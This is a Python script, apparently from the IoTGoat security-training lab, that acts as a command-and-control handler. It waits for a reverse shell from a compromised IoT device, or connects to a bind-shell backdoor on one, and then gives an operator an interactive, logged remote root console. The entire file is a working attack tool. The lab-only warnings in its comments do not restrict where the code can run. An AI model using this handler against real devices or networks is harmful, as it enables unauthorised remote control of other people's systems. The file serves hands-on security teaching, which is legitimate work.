#!/usr/bin/env python3
"""
c2_handler.py - Minimal command-and-control handler for the IoTGoat lab.

Catches the reverse shell (or bind-shell backdoor) from the compromised device
and gives a small interactive console, logging the session to a file. This is a
teaching artefact that shows how a bot "phones home" and is driven over a root
channel - it is intentionally minimal and NOT a general-purpose C2 framework.

    FOR AUTHORISED USE ONLY, IN YOUR OWN ISOLATED LAB.

Usage (reverse shell - device connects back to you):
    python3 c2_handler.py --lhost 192.168.1.50 --lport 4444

Usage (connect out to a bind-shell backdoor on the device):
    python3 c2_handler.py --connect 192.168.1.1 --lport 9999
"""
import argparse
import datetime
import socket
import sys
import threading

LOGFILE = "c2-session.log"


def log(line: str):
    with open(LOGFILE, "a", encoding="utf-8", errors="replace") as fh:
        fh.write(line)


def pump(src: socket.socket, dst, tag: str):
    """Relay bytes from a socket to a stream, logging as we go."""
    while True:
        try:
            data = src.recv(4096)
        except OSError:
            break
        if not data:
            break
        text = data.decode(errors="replace")
        dst.write(text)
        dst.flush()
        log(text)
    try:
        src.close()
    except OSError:
        pass


def interact(conn: socket.socket, peer):
    stamp = datetime.datetime.now().isoformat(timespec="seconds")
    banner = f"\n===== C2 session with {peer} at {stamp} =====\n"
    print(banner, end="")
    log(banner)
    # device -> our screen
    threading.Thread(target=pump, args=(conn, sys.stdout, "in"),
                     daemon=True).start()
    # our keyboard -> device
    try:
        for line in sys.stdin:
            conn.sendall(line.encode())
            log(line)
    except (BrokenPipeError, KeyboardInterrupt):
        pass
    finally:
        conn.close()
        print("\n[*] Session closed.")


def listen(lhost, lport):
    srv = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    srv.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
    srv.bind((lhost, lport))
    srv.listen(1)
    print(f"[*] Listening on {lhost}:{lport} for the device to call back ...")
    conn, peer = srv.accept()
    print(f"[+] Connection from {peer[0]}:{peer[1]}")
    interact(conn, f"{peer[0]}:{peer[1]}")


def connect(host, port):
    print(f"[*] Connecting to backdoor at {host}:{port} ...")
    conn = socket.create_connection((host, port), timeout=10)
    print("[+] Connected")
    interact(conn, f"{host}:{port}")


def main():
    ap = argparse.ArgumentParser(description=__doc__,
                                 formatter_class=argparse.RawDescriptionHelpFormatter)
    ap.add_argument("--lhost", default="0.0.0.0", help="address to listen on")
    ap.add_argument("--lport", type=int, default=4444, help="port")
    ap.add_argument("--connect", metavar="HOST",
                    help="instead of listening, connect out to a bind shell")
    args = ap.parse_args()

    print("  IoTGoat C2 handler  --  authorised lab use only\n")
    try:
        if args.connect:
            connect(args.connect, args.lport)
        else:
            listen(args.lhost, args.lport)
    except KeyboardInterrupt:
        print("\n[*] Bye.")


if __name__ == "__main__":
    main()
